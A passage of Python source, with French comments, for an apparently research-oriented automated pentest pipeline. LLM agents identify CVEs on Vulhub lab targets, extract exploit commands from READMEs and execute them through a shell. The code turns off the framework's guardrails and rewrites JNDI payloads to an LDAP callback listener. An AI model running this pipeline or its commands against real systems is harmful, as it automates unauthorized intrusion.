"""
Pipeline multi-agent complet : IP → Reconnaissance → CVE → Exploitation.
Architecture inspirée de PenAgent (Liu et al., 2026).
Entièrement local, $0.000000.
"""
import asyncio, os, sys, json, time
import re, subprocess, hashlib
import requests
import urllib3
import urllib.parse
from pathlib import Path
from urllib.parse import urlparse
# Labo Vulhub : cibles en HTTP ou TLS auto-signé, verify=False est assumé ->
# on coupe le bruit des InsecureRequestWarning (ne change aucun comportement réseau).
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
# Confidentialite : forcer litellm (couche de routage de CAI) a utiliser sa table
# de prix EMBARQUEE au lieu de la telecharger depuis raw.githubusercontent au
# demarrage. C'etait la seule connexion non-locale mesuree (strace) du pipeline,
# et elle ne transporte aucune donnee sensible -- mais la supprimer rend le
# pipeline etanche par defaut (zero egress verifie) et plus rapide.
os.environ.setdefault("LITELLM_LOCAL_MODEL_COST_MAP", "True")
# Mode air-gap strict (optionnel) : AIRGAP=1 coupe en plus tout fallback reseau
# d'identification/documentation (NVD, GitHub Vulhub). Les CVE hors KB echouent
# alors proprement au lieu de tenter une requete externe -- garantie d'etancheite
# independante de la couverture de la KB. Lu par les agents cve_id / doc / exploit.
AIRGAP = os.environ.get("AIRGAP", "").strip().lower() not in ("", "0", "false", "no")
# Chemins centralises dans config.py (derives du depot, portables, surchargeables
# par variable d'environnement). VULHUB_KB sert a la resolution des chemins README
# cote pipeline ; l'identification CVE et les oracles lisent VULHUB_KB_EXT (deux
# curations distinctes du champ `feasible`, cf. agent_cve_id / batch_eval).
from config import VULHUB_PATH as VULHUB_DIR, VULHUB_KB as KB_CANONICAL, CACHE_DIR as RESULTS_DIR
KB_RAG = KB_INTRA = KB_V3 = KB_CANONICAL  # alias historiques : meme fichier
# Priorise les modules locaux du dépôt dans le path d'import.
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

os.environ['OLLAMA'] = 'true'
os.environ['OLLAMA_API_BASE'] = 'http://localhost:11434/v1'
os.environ['CAI_GUARDRAILS'] = 'false'

# Dispatcher de backend LLM : par defaut (aucune variable d'env) comportement
# identique a Ollama natif. Permet de rejouer le meme pipeline sur un modele
# proprietaire via LLM_BACKEND=openai / LLM_MODEL=... pour une comparaison
# controlee local vs proprietaire (meme pipeline, meme oracle, meme corpus).
import llm_backend as _llm

try:
    from openai import AsyncOpenAI
    from cai.sdk.agents import OpenAIChatCompletionsModel, Agent, Runner
    from cai.sdk.agents import set_tracing_disabled
    from cai.sdk.agents.models._openai_shared import set_use_responses_by_default
    _HAS_AGENT_SDK = True
except ImportError:
    _HAS_AGENT_SDK = False
from tool_wrapper import network_only_command
from fewshot_db import get_fewshot
from agent_recon import reconnaissance
from agent_cve_id import identify_cve
from agent_doc import find_doc
from pydantic import BaseModel, Field
import stateful_auto as _stateful
from batch_eval import type_oracle, STRUCTURAL_ORACLES, TYPE_ORACLES
from agent_exploit_hierarchy import try_exploit_hierarchy

if _HAS_AGENT_SDK:
    set_tracing_disabled(True)
    set_use_responses_by_default(False)
    client = _llm.make_async_openai_client()
else:
    client = None
SUCCESS_MARKER = "root:x:0:0"  # default
OLLAMA_URL = os.environ.get("LLM_BASE_URL", "http://localhost:11434").rstrip("/") + "/api/generate"
MODEL = _llm.resolve_model(os.environ.get("PIPELINE_MODEL", "qwen2.5:7b"))
MODEL_RECON = os.environ.get("MODEL_RECON", "")
MODEL_EXPLOIT = os.environ.get("MODEL_EXPLOIT", "")
MODEL_EXPLOIT_RETRY = os.environ.get("MODEL_EXPLOIT_RETRY", "")

def _extract_alias_segments(cmd_list: list) -> list:
    """Extrait les segments d'alias Apache-like (/icons/, /cgi-bin/, ...)
    qui precedent un traversal dans une liste de commandes curl, pour
    retrouver les autres alias qu'un README ne mentionne pas forcement
    tous (CVE-2021-42013 et CVE-2021-41773 n'en montrent chacun qu'un)."""
    segs = []
    for cmd in cmd_list:
        for m in re.finditer(r'(/[A-Za-z0-9_\-]+/)(?:\.%|\.\./|%2e|%252e)', cmd, re.IGNORECASE):
            seg = m.group(1)
            if seg not in segs:
                segs.append(seg)
    return segs


def _llm_needs_path_as_is(cmd: str) -> bool:
    """Decision LLM: la commande curl a-t-elle besoin de --path-as-is ?
    Remplace la regle codee en dur. Prompt en 2 etapes (extraction du chemin
    puis jugement) pour eviter le sur-declenchement sur les query strings
    contenant 'file' (ex: ?url=file://). Valide 6/6 stable sur le corpus."""
    prompt = f"""Voici une commande curl:
{cmd}

Etape 1: extrais l'URL complete.
Etape 2: identifie le CHEMIN = ce qui vient APRES le nom d'hote et AVANT le '?' (s'il y a un '?'). Tout ce qui suit '?' est la query string, PAS le chemin.
Etape 3: le chemin (etape 2 uniquement) contient-il '../' ou '%2e' ou '%2f' ou '%2F' ?

Reponds en JSON: {{"chemin": "<le chemin extrait>", "path_as_is": true/false}}
path_as_is est true SEULEMENT si l'etape 3 est oui."""
    try:
        r = _llm.post(OLLAMA_URL, json={
            "model": MODEL, "prompt": prompt,
            "stream": False, "options": {"temperature": 0.0}}, timeout=180)
        resp = r.json()["response"]
        m = re.search(r'"path_as_is"\s*:\s*(true|false)', resp)
        if m:
            return m.group(1) == "true"
        return "%" in cmd or "../" in cmd
    except Exception:
        return "%" in cmd or "../" in cmd

# Chemins vers les READMEs Vulhub pour Dynamic Few-Shot

def _load_readme_paths(
    kb_path=None
) -> dict:
    if kb_path is None:
        kb_path = str(KB_RAG)
    try:
        data = json.load(open(kb_path))
        return {
            r["cve_id"]: r["readme_path"]
            for r in data
            if r.get("readme_path") and r.get("feasible")
        }
    except Exception:
        return {}


# Sous-chemins RELATIFS au dossier Vulhub, rendus absolus et portables via
# VULHUB_DIR (= ~/vulhub). Ne remplace pas la detection automatique : _find_readme
# complete par la KB puis par un glob ~/vulhub/**/<cve>/README.md.
_CVE_README_SUBPATHS = {
    "CVE-2021-41277": "metabase/CVE-2021-41277/README.md",
    "CVE-2025-29927": "next.js/CVE-2025-29927/README.md",
    "SOLR-FILEREAD":  "solr/Remote-Streaming-Fileread/README.md",
    "CVE-2021-25646": "apache-druid/CVE-2021-25646/README.md",
    "CVE-2018-8715":  "appweb/CVE-2018-8715/README.md",
    "CVE-2026-22777": "comfyui/CVE-2026-22777/README.md",
    "CVE-2022-34265": "django/CVE-2022-34265/README.md",
    "CVE-2021-35042": "django/CVE-2021-35042/README.md",
    "CVE-2025-30208": "vite/CVE-2025-30208/README.md",
    "CVE-2021-28164": "jetty/CVE-2021-28164/README.md",
    "CVE-2021-41773": "httpd/CVE-2021-41773/README.md",
    "CVE-2021-42013": "httpd/CVE-2021-42013/README.md",
    "CVE-2017-12636": "couchdb/CVE-2017-12636/README.md",
    "CVE-2024-36401": "geoserver/CVE-2024-36401/README.md",
}
CVE_README_PATHS = {k: str(VULHUB_DIR / v) for k, v in _CVE_README_SUBPATHS.items()}
CVE_README_PATHS.update(_load_readme_paths())   # compléter depuis vulhub_kb.json

class PentestAction(BaseModel):
    thought: str = Field(..., description="Analyse courte du résultat précédent et plan d'action")
    command: str = Field(..., description="La commande shell exacte à exécuter")


def _find_readme(cve_id: str) -> str:
    """Trouve automatiquement le README Vulhub pour une CVE donnée.
    Cherche d'abord dans vulhub_kb.json, puis par pattern matching dans ~/vulhub/.
    """
    # 1. Cherche dans CVE_README_PATHS (dict existant)
    if cve_id in CVE_README_PATHS:
        path = CVE_README_PATHS[cve_id]
        if Path(path).exists():
            return path
    # 2. Cherche dans vulhub_kb.json
    kb_path = Path(__file__).parent / "data" / "vulhub_kb.json"
    try:
        kb = json.load(open(kb_path))
        entry = next((e for e in kb if e.get("cve_id") == cve_id), None)
        if entry and entry.get("readme_path") and Path(entry["readme_path"]).exists():
            return entry["readme_path"]
    except Exception:
        pass
    # 3. Pattern matching dans ~/vulhub/
    vulhub_base = Path.home() / "vulhub"
    if vulhub_base.exists():
        matches = list(vulhub_base.rglob(f"{cve_id}/README.md"))
        if matches:
            return str(matches[0])
    return ""


def _extract_from_readme_raw(cve_id: str, target_url: str, error_context: dict = None) -> dict:
    """Extrait depuis le README : séquence ordonnée de commandes ET marqueur de succès.
    Retourne {"sequence": [...], "success_marker": "..."} ou {} si échec.
    Entièrement automatique, aucun payload codé en dur.

    Si error_context est fourni (dict avec "commands", "response", "marker"),
    le prompt inclut les commandes échouées et la réponse HTTP, permettant au
    LLM de diagnostiquer et corriger l'erreur (error-aware retry).
    """
    readme_path = _find_readme(cve_id)
    if not readme_path:
        print(f"      [extract] README introuvable pour {cve_id}")
        return {}
    try:
        # Condition F : description NVD au lieu du README
        if os.environ.get('CONDITION_F_CVE') == cve_id and os.environ.get('CONDITION_F_OVERRIDE'):
            readme = os.environ['CONDITION_F_OVERRIDE']
            print(f"      [condition F: description NVD utilisée]")
        else:
            readme = open(readme_path).read()
        # Chemin répertoire vulhub + décomposition host/port pour scripts python
        vulhub_dir = str(Path(readme_path).parent) if readme_path else ""
        _parsed = urlparse(target_url)
        _host = _parsed.hostname or "127.0.0.1"
        _port = str(_parsed.port) if _parsed.port else "80"
        # Si le README mentionne poc.py ET que le fichier existe réellement dans vulhub_dir
        _poc_file_exists = any(
            (Path(vulhub_dir) / name).exists()
            for name in ("poc.py", "exploit.py")
        ) if vulhub_dir else False
        _has_poc = _poc_file_exists and ("poc.py" in readme or "exploit.py" in readme)
        _poc_hint = (
            "\nNOTE: This README references a local Python script (poc.py or exploit.py). "
            "You MUST use python3 for the exploit command, NOT curl. "
            "The script may take <host> <port> as separate arguments, not a URL.\n"
        ) if _has_poc else ""
        prompt = (
            "You are analyzing a Vulhub README for " + cve_id + ".\n"
            "Target URL: " + target_url + " (host: " + _host + ", port: " + _port + ")\n"
            + (("Vulhub exploit directory: " + vulhub_dir + "\n") if vulhub_dir else "")
            + "\nREADME:\n---\n" + readme + "\n---\n\n"
            + _poc_hint
            + "FIRST, decide the STRUCTURE of the exploit section:\n"
            "- CHAIN: every request depends on the previous one (e.g. login then act, or step 2 needs a value from step 1's response). There is only ONE way to exploit the bug.\n"
            "- ALTERNATIVES: the README shows two or more INDEPENDENT or CONDITIONAL ways to trigger the SAME vulnerability (e.g. \"this also discloses a file\", \"with mod X enabled, you can also run commands\", a second curl example that is not a continuation of the first). Each alternative stands on its own, is NOT chained to the others, and may need a DIFFERENT success marker (e.g. one alternative discloses a file, another runs a command).\n\n"
            "Extract these things:\n"
            "1. ALL commands needed to exploit this vulnerability via the PRIMARY (first-shown) technique, IN ORDER, under \"sequence\".\n"
            + (
            "   IMPORTANT: This README references a local Python script (poc.py or exploit.py) that EXISTS on disk. "
            "Use python3 with the absolute path: " + vulhub_dir + "/<script.py>. "
            "If the script takes <host> <port> as separate args (not a URL), use host=" + _host + " and the port from the README.\n"
            if _has_poc else
            "   IMPORTANT: Use ONLY curl or wget commands. Do NOT use python3, poc.py, or any local script — no such file exists on disk. "
            "All payloads must be valid JSON embedded in curl -d. Escape all double quotes inside JSON strings with \\\".\n"
            ) +
            "   Replace any placeholder IP/port with the target. " + target_url + "\n"
            "2. If the structure is ALTERNATIVES, extract each OTHER independent/conditional technique as its own ordered list of commands, under \"alternatives\": a list of {\"sequence\": [...], \"success_marker\": \"...\"} objects, one per alternative, each with ITS OWN success marker. If the structure is CHAIN, \"alternatives\" MUST be an empty list.\n"
            "3. A VERIFICATION command for the primary sequence: a final curl GET or python3 command that checks the result. Add it as the LAST step of \"sequence\".\n"
            "4. The SUCCESS MARKER: exact short string that appears in the command output.\n"
            "   For file_read CVEs, use a string from the FILE CONTENT (e.g. root:x:0:0), NOT the filename.\n"
            "   For RCE CVEs, use \"uid=\" as the marker.\n"
            "   For auth_bypass CVEs, use a string from the protected page content.\n"
            "5. marker_confidence: \"high\" if the success_marker string appears LITERALLY in a command output or response example in the README above; \"low\" if you guessed or inferred it.\n\n"
            'Return ONLY: {"sequence": [{"cmd": "curl ...", "purpose": "..."}], "success_marker": "...", "marker_confidence": "high", "alternatives": [{"sequence": [{"cmd": "curl ...", "purpose": "..."}], "success_marker": "..."}]}\n'
            "CRITICAL: every cmd field must start with curl, wget, or python3. No raw HTTP. No explanation. No markdown.\n"
           "CRITICAL: Remove any example credentials (like vulhub:vulhub@, admin:admin@) from URLs. The target has no authentication unless the exploit specifically requires it.\n"
            "CRITICAL: The VERIFICATION step must check the ACTUAL effect of the exploit, not run arbitrary commands like id or whoami.\n"
            "CRITICAL: For config injection exploits, verify by reading the modified config, not by running system commands.\n"
            "IMPORTANT: For auth_bypass CVEs:\n"
            "  - FIRST step: access the protected resource WITHOUT any bypass (to confirm 401/403).\n"
            "  - SECOND step: access WITH the bypass header/token.\n"
            "  - The success marker must be visible in the SECOND step response.\n"
            "IMPORTANT: For RCE CVEs that create a route or backdoor, ALWAYS add a final verification step that triggers the backdoor with ?cmd=id or similar.\n"
            "IMPORTANT: For multi-step exploits, extract ALL steps including the final trigger command, even if shown only as a URL in the README.\n"
            "IMPORTANT: For script injection CVEs (Elasticsearch script_fields, Groovy, MVEL, etc.), the index must NOT be empty. ALWAYS include a first step that inserts at least one document into the target index before running the search/exploit query."
        )
        if error_context:
            _ec_cmds = error_context.get("commands", [])
            _ec_resp = (error_context.get("response", "") or "")[:2000]
            _ec_marker = error_context.get("marker", "")
            _cmd_block = "\n".join(f"  Step {i+1}: {c}" for i, c in enumerate(_ec_cmds))
            prompt += (
                "\n\n=== PREVIOUS ATTEMPT FAILED ===\n"
                "The commands below were tried but FAILED. Analyze the server response to understand WHY.\n\n"
                f"FAILED COMMANDS:\n{_cmd_block}\n\n"
                f"SERVER RESPONSE:\n---\n{_ec_resp}\n---\n\n"
                f"EXPECTED MARKER (not found): {_ec_marker}\n\n"
                "Common error causes:\n"
                "- Wrong URL encoding (double-encoded %%25 instead of %%, or missing encoding)\n"
                "- Wrong namespace, table name, index name, or feature type\n"
                "- Missing or wrong HTTP headers\n"
                "- Wrong API endpoint path or version\n"
                "- JSON payload syntax errors (unescaped quotes, wrong nesting)\n"
                "- Missing prerequisite step (create index/data before querying)\n"
                "- Wrong HTTP method (GET vs POST vs PUT)\n\n"
                "DIAGNOSE the specific error from the server response above, then generate CORRECTED commands.\n"
                "Do NOT simply repeat the same commands — fix the specific issue identified.\n"
            )
            print(f"      [error-aware retry: {len(_ec_cmds)} commandes echouees, reponse {len(_ec_resp)} chars]")
        r = _llm.post(OLLAMA_URL,
                      json={"model": MODEL, "prompt": prompt,
                            "stream": False, "options": {"temperature": 0.0}},
                      timeout=300)
        raw = r.json()["response"].strip().replace("```json","").replace("```","").strip()
        # Nettoyage robuste avant parsing JSON
        # Remplacer les apostrophes échappées invalides en JSON (' -> ')
        raw = raw.replace("\'", "'")
        try:
            result = json.loads(raw)
        except json.JSONDecodeError:
            # Fallback : extraire uniquement les champs cmd et purpose avec regex
            cmds = re.findall(r'"cmd"\s*:\s*"((?:[^"\\]|\\.)*)"', raw)
            purposes = re.findall(r'"purpose"\s*:\s*"((?:[^"\\]|\\.)*)"', raw)
            marker_match = re.search(r'"success_marker"\s*:\s*"((?:[^"\\]|\\.)*)"', raw)
            if cmds:
                result = {
                    "sequence": [{"cmd": c, "purpose": p} for c, p in zip(cmds, purposes or [""] * len(cmds))],
                    "success_marker": marker_match.group(1) if marker_match else "uid="
                }
            else:
                result = {}
        def _clean_variant(sequence, success_marker, target_url):
            """Sanitize LLM-generated commands before execution.

            Only three categories of transformation are applied:
            1. LLM output formatting — fix JSON escape artifacts
            2. Placeholder resolution — replace README placeholders with target
            3. Path traversal flag — LLM-decided --path-as-is injection
            """
            parsed = urllib.parse.urlparse(target_url)
            host_only = parsed.hostname

            _PLACEHOLDER_RE = re.compile(
                r'(?:your[_-]ip|target[_-](?:ip|host)|TARGET[_-]HOST'
                r'|RHOST|attacker[_-]ip|attackerip'
                r'|ATTACKER[_-]IP|LHOST|<host>|<ip>)'
                r'(:\d+)?',
                re.IGNORECASE
            )

            _CORRUPT_HOST_RE = re.compile(
                r'(?:localocalhost|locahost|locallhost|loaclhost'
                r'|localhost|loclhost|loocalhost|locaclhost'
                r'|loalhost|loclahost|localhostt)'
            )

            for s in sequence:
                cmd = s["cmd"]
                cmd = cmd.replace('\\"', '"').replace("\\'", "'")
                cmd = cmd.strip().rstrip(",").rstrip()
                if cmd.count("'") % 2 != 0:
                    cmd += "'"
                cmd = _PLACEHOLDER_RE.sub(
                    lambda m: host_only + (m.group(1) or ""), cmd
                )
                cmd = _CORRUPT_HOST_RE.sub(host_only, cmd)
                if "--path-as-is" not in cmd and _llm_needs_path_as_is(cmd):
                    cmd = cmd.replace("curl ", "curl --path-as-is ", 1)
                s["cmd"] = cmd

            return sequence, success_marker

        if "sequence" in result and "success_marker" in result:
            result["sequence"], result["success_marker"] = _clean_variant(
                result["sequence"], result.get("success_marker", ""), target_url
            )

            # Nettoyer les alternatives indépendantes/conditionnelles (solution parfaite :
            # un README peut présenter plusieurs techniques indépendantes pour la même CVE,
            # pas une chaîne forcée. Chaque alternative reçoit le même nettoyage déterministe
            # que la séquence primaire, avec son propre marqueur de succès.)
            cleaned_alternatives = []
            for alt in result.get("alternatives", []) or []:
                alt_seq = alt.get("sequence", [])
                alt_marker = alt.get("success_marker", "")
                if not alt_seq or not alt_marker:
                    continue
                for s in alt_seq:
                    s["cmd"] = s.get("cmd", "")
                alt_seq, alt_marker = _clean_variant(alt_seq, alt_marker, target_url)
                if alt_seq and alt_marker:
                    cleaned_alternatives.append({"sequence": alt_seq, "success_marker": alt_marker})
            result["alternatives"] = cleaned_alternatives
            return result
    except Exception as e:
        print(f"      [extract error: {e}]")
    return {}


def _unescape_quotes_if_broken(payload_str):
    """Si payload_str est deja du JSON valide, ne rien changer (un \" y est
    un echappement JSON legitime). Sinon, un backslash suivi d'un guillemet
    simple ou double n'a aucune syntaxe legitime (XML, texte, formulaires) :
    c'est systematiquement un reliquat d'echappement shell rate du LLM."""
    try:
        json.loads(payload_str)
        return payload_str
    except Exception:
        return payload_str.replace("\\'", "'").replace('\\"', '"')


def _extract_curl_payload(cmd: str):
    """Extrait le payload -d/--data/--data-raw d'une commande curl sans se fier
    a la semantique d'echappement shell POSIX (le LLM ne produit pas toujours
    du shell valide : \\' n'echappe rien a l'interieur de guillemets simples).
    Repere le flag, le guillemet ouvrant, et prend tout jusqu'a la DERNIERE
    occurrence de ce meme guillemet qui est suivie (apres espaces) de la fin
    de la commande ou d'un autre flag (` -X`, ` -H`, etc). Retourne
    (payload_str, span_start, span_end) ou span couvre les guillemets inclus,
    ou None si rien trouve.
    """
    m = re.search(r"--data-raw\b|--data\b|-d\b", cmd)
    if not m:
        return None
    i = m.end()
    while i < len(cmd) and cmd[i] == ' ':
        i += 1
    if i >= len(cmd) or cmd[i] not in ("'", '"'):
        return None
    quote = cmd[i]
    start = i + 1
    positions = [p for p in range(len(cmd) - 1, start - 1, -1) if cmd[p] == quote]
    for end in positions:
        if end <= start:
            continue
        rest = cmd[end + 1:].lstrip()
        if rest == "" or rest.startswith("-"):
            return _unescape_quotes_if_broken(cmd[start:end]), i, end + 1
    if positions:
        end = positions[0]
        return _unescape_quotes_if_broken(cmd[start:end]), i, end + 1
    return None


def _curl_to_requests(cmd: str) -> str:
    """Convertit une commande curl en appel requests Python.
    Gère les payloads JSON complexes qui cassent le shell.
    Retourne la réponse HTTP sous forme de string.
    """
    try:
        # Extraire le payload d'abord, et chercher methode/URL/headers
        # SEULEMENT en dehors de son empan : un payload XML/JSON contient
        # souvent ses propres URLs (namespaces, schemas), qui ne doivent
        # jamais etre confondues avec la cible reelle, quel que soit
        # l'ordre des arguments dans la commande curl generee par le LLM.
        _extracted = _extract_curl_payload(cmd)
        if _extracted:
            body = _extracted[0]
            cmd_outside = cmd[:_extracted[1]] + cmd[_extracted[2]:]
        else:
            body = None
            cmd_outside = cmd

        # Méthode HTTP
        method = "GET"
        if "-X POST" in cmd_outside or "--request POST" in cmd_outside:
            method = "POST"
        elif "-X PUT" in cmd_outside:
            method = "PUT"
        elif "-X DELETE" in cmd_outside:
            method = "DELETE"

        # URL
        url_match = re.search(r"https?://[^ ]+", cmd_outside)
        if not url_match:
            return ""
        url = url_match.group(0).strip("'").strip('"')

        # Headers
        headers = {}
        for h in re.findall(r'-H\s+[\'"]([^\'"]+)[\'"]', cmd_outside):
            if ":" in h:
                k, v = h.split(":", 1)
                headers[k.strip()] = v.strip()
        if body is not None:
            try:
                # Normalise literal newlines in JSON body before parsing
                body = body.replace(chr(13)+chr(10), chr(92)+"n").replace(chr(10), chr(92)+"n")
                try:
                    _parsed = json.loads(body)
                except Exception:
                    # Réparer les " non échappés dans les arrays ["sh","-c","cmd"]
                    def _fix_arr(s):
                        out, i = [], 0
                        while i < len(s):
                            if s[i] == '[':
                                end = s.find(']', i)
                                if end > i and '"' in s[i:end+1]:
                                    inner = s[i+1:end]
                                    if not '\\"' in inner:
                                        inner = inner.replace('"', '\\"')
                                    out.append('[' + inner + ']')
                                    i = end + 1
                                    continue
                            out.append(s[i])
                            i += 1
                        return ''.join(out)
                    body = _fix_arr(body)
                    _parsed = json.loads(body)
                body = _parsed
                r = requests.request(method, url, headers=headers, json=body, timeout=30, verify=False)
            except Exception:
                r = requests.request(method, url, headers=headers, data=body, timeout=30, verify=False)
        else:
            r = requests.request(method, url, headers=headers, timeout=30, verify=False)

        # Si 401, réessayer sans credentials dans l'URL
        if r.status_code == 401 and "@" in url:
            url_no_cred = re.sub(r"https?://[^@]+@", lambda m: m.group(0).split("://")[0] + "://", url)
            if body:
                r = requests.request(method, url_no_cred, headers=headers, json=body if isinstance(body, dict) else None,
                                data=body if isinstance(body, str) else None, timeout=30, verify=False)
            else:
                r = requests.request(method, url_no_cred, headers=headers, timeout=30, verify=False)

        return "HTTP/" + str(r.status_code) + "\n" + r.text[:500]
    except Exception as e:
        return f"[requests error: {e}]"


def _rewrite_jndi_oob(cmd: str, callback: str) -> str:
    """Réécrit ${jndi:...} vers le listener OOB local (callback =
    hôte:port/jeton), accolades imbriquées comprises (ex. ${sys:java.version}),
    pour confirmer une RCE aveugle sans réponse HTTP directe."""
    out, i = [], 0
    while True:
        k = cmd.find("${jndi:", i)
        if k < 0:
            out.append(cmd[i:]); break
        out.append(cmd[i:k])
        depth, j = 0, k
        while j < len(cmd):
            if cmd[j] == "{": depth += 1
            elif cmd[j] == "}":
                depth -= 1
                if depth == 0: break
            j += 1
        out.append("${jndi:ldap://" + callback + "}")
        i = j + 1
    return "".join(out)


def _run_cmd(cmd: str) -> str:
    """Exécute une commande curl de façon robuste.
    Utilise subprocess pour les commandes simples,
    requests Python pour les payloads complexes.
    """
    _cb = os.environ.get("OOB_CALLBACK")
    if _cb and "${jndi:" in cmd:
        cmd = _rewrite_jndi_oob(cmd, _cb)
        print(f"      [OOB] callback reecrit -> ldap://{_cb}")
    # Si payload JSON complexe, écrire dans un fichier temp pour éviter les problèmes d'échappement shell
    if '-d' in cmd and (cmd.count('\"') > 2 or cmd.count('"') > 2 or "\\'" in cmd):
        extracted = _extract_curl_payload(cmd)
        if extracted:
            payload_str, _span_start, _span_end = extracted
            # Réparer les " non échappés dans les arrays JS type ["sh","-c","cmd"]
            try:
                json.loads(payload_str)
            except Exception:
                def _escape_inner_arrays(s):
                    result = []
                    i = 0
                    while i < len(s):
                        if s[i] == '[' and i > 0 and '"' in s[i:s.find(']', i)+1]:
                            end = s.find(']', i)
                            if end > i:
                                inner = s[i+1:end]
                                if '"' in inner and not '\\"' in inner:
                                    fixed_inner = inner.replace('"', '\\"')
                                    result.append('[' + fixed_inner + ']')
                                    i = end + 1
                                    continue
                        result.append(s[i])
                        i += 1
                    return ''.join(result)
                candidate = _escape_inner_arrays(payload_str)
                try:
                    json.loads(candidate)
                    payload_str = candidate
                    print(f"      [payload JSON réparé (arrays)]")
                except Exception:
                    pass
            # Réparer les " non échappés dans les valeurs string du JSON
            try:
                json.loads(payload_str)
            except Exception:
                _fixed = []
                _in_str = False
                _i = 0
                _chars = payload_str
                while _i < len(_chars):
                    c = _chars[_i]
                    if c == '\\':
                        _fixed.append(c)
                        _fixed.append(_chars[_i+1] if _i+1 < len(_chars) else '')
                        _i += 2
                        continue
                    if c == '"':
                        if _in_str:
                            rest = _chars[_i+1:].lstrip()
                            if rest and rest[0] in ':,}]':
                                _in_str = False
                                _fixed.append(c)
                            else:
                                _fixed.append('\\"')
                        else:
                            _in_str = True
                            _fixed.append(c)
                    else:
                        _fixed.append(c)
                    _i += 1
                _candidate = ''.join(_fixed)
                try:
                    json.loads(_candidate)
                    payload_str = _candidate
                    print(f"      [payload JSON réparé]")
                except Exception:
                    pass
            # Valider et réparer le JSON si nécessaire (strings JS avec guillemets internes)
            try:
                json.loads(payload_str)
            except Exception:
                def _fix_js_str(mm):
                    inner = mm.group(1)
                    inner = re.sub(r'(?<!\\)"', r'\\"', inner)
                    return f'"function":"{inner}"'
                payload_str2 = re.sub(r'"function":"(.*?)"(?=,|\})', _fix_js_str, payload_str, flags=re.DOTALL)
                try:
                    json.loads(payload_str2)
                    payload_str = payload_str2
                except Exception:
                    pass
            tmp_path = f"/tmp/payload_{hashlib.md5(payload_str.encode()).hexdigest()[:8]}.json"
            with open(tmp_path, 'w') as _pf:
                _pf.write(payload_str)
            cmd = cmd[:_span_start] + f"@{tmp_path}" + cmd[_span_end:]
            print(f"      [payload écrit dans {tmp_path}]")
    # Détecter si le payload est complexe (apostrophes imbriquées, JSON avec échappements)
    has_complex_payload = (
        "-d" in cmd and (
            "\'" in cmd or
            '\"' in cmd or
            "\n" in cmd or
            "\\\"" in cmd or
            cmd.count("'") > 4
        )
    )
    # URLs avec caractères SQL spéciaux → requests Python
    if any(c in cmd for c in [")", "(", ";", "#"]) and "-d" not in cmd:
        has_complex_payload = True
    if has_complex_payload:
        print(f"      [mode: requests Python (payload complexe)]")
        result = _curl_to_requests(cmd)
        # Fallback subprocess si requests échoue (payload avec guillemets imbriqués)
        if result.startswith("[requests error:"):
            r2 = subprocess.run(cmd, shell=True, capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=30)
            alt = r2.stdout + r2.stderr
            if alt.strip():
                print(f"      [mode: subprocess fallback]")
                return alt
        return result
    else:
        cmd_strip = cmd.strip()
        allowed = (
            cmd_strip.startswith("curl") or
            cmd_strip.startswith("wget") or
            cmd_strip.startswith("python3") or
            (cmd_strip.startswith("echo") and "python3" in cmd_strip)
        )
        if not allowed:
            return "[BLOCKED] Only network commands allowed."
        _timeout = 60 if cmd_strip.startswith("python3") or (cmd_strip.startswith("echo") and "python3" in cmd_strip) else 30
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=_timeout)
        return result.stdout + result.stderr


def _infer_marker_from_response(sequence: list, target_url: str) -> str:
    """Exécute la dernière étape de la séquence et demande au LLM
    d'identifier le marqueur de succès depuis la vraie réponse HTTP.
    Retourne le marqueur validé ou chaîne vide si échec.
    """
    if not sequence:
        return ""
    
    # Exécuter la dernière étape (étape de vérification)
    last_step = sequence[-1]
    cmd = last_step["cmd"]
    
    try:
        response = _run_cmd(cmd)
        if not response or "error" in response.lower()[:50]:
            return ""
        
        # Tronquer la réponse pour le LLM
        response_snippet = response[:800]
        
        prompt = (
            "You are analyzing an HTTP response from a vulnerability exploit.\n"
            "Target: " + target_url + "\n\n"
            "HTTP RESPONSE:\n---\n" + response_snippet + "\n---\n\n"
            "Task: Identify the shortest string in this response that PROVES the exploit succeeded.\n"
            "Rules:\n"
            "- The string must be LITERALLY present in the response above.\n"
            "- Choose the most specific and unique string (avoid generic words like 'OK' or 'true').\n"
            "- For file_read exploits: pick a string from the file content (e.g. 'root:x:0:0').\n"
            "- For auth_bypass: pick a string that only appears after successful authentication.\n"
            "- For RCE: pick the command output (e.g. 'uid=0(root)').\n"
            "- If the response shows an ERROR or no exploit evidence: return empty string.\n\n"
            'Return ONLY: {"marker": "exact_string_here"} or {"marker": ""} if no evidence.\n'
            "No explanation. No markdown."
        )
        
        r = _llm.post(OLLAMA_URL,
                      json={"model": MODEL, "prompt": prompt,
                            "stream": False, "options": {"temperature": 0.3}},
                      timeout=180)
        
        raw = r.json()["response"].strip().replace("```json", "").replace("```", "").strip()
        
        data = json.loads(raw)
        marker = data.get("marker", "").strip()
        
        # Validation : le marqueur doit être littéralement dans la réponse
        if marker and marker in response:
            print(f"      [marqueur validé depuis réponse réelle: {marker[:40]}]")
            return marker
        else:
            print(f"      [marqueur inféré absent de la réponse, ignoré]")
            return ""
            
    except Exception as e:
        print(f"      [infer_marker error: {e}]")
        return ""
def build_exploit_instructions(cve_info: dict, service_info: dict) -> tuple:
    """Retourne (instructions: str, sequence: list, success_marker: str, alternatives: list).
    alternatives : techniques independantes/conditionnelles pour la meme CVE, extraites
    du meme README quand il ne decrit pas une chaine unique forcee (ex: CVE-2021-42013
    qui montre file_read via /icons/ ET RCE conditionnelle via /cgi-bin/ comme deux
    demonstrations distinctes, pas une seule sequence).
    """
    cve_id    = cve_info.get("cve_id", "unknown")
    vuln_type = cve_info.get("type", "unknown")
    context   = cve_info.get("context", "")
    target_url = f"http://localhost:{service_info.get('port', 8080)}"

    # Extraction automatique depuis le README
    extracted = _extract_from_readme_raw(cve_id, target_url)
    sequence  = extracted.get("sequence", [])
    auto_marker = extracted.get("success_marker", "")
    alternatives = extracted.get("alternatives", []) or []
    if alternatives:
        print(f"      [extract: {len(alternatives)} alternative(s) independante(s) detectee(s) dans le README]")

    # Priorité au marqueur KB si plus court/générique que celui du LLM
    try:
        _kb2 = json.load(open(KB_INTRA))
        _e2 = next((e for e in _kb2 if e.get("cve_id") == cve_id), None)
        if _e2 and _e2.get("success_marker") and len(_e2["success_marker"]) <= len(auto_marker or "x"*50):
            auto_marker = _e2["success_marker"]
    except Exception:
        pass

    if sequence:
        if len(sequence) == 1:
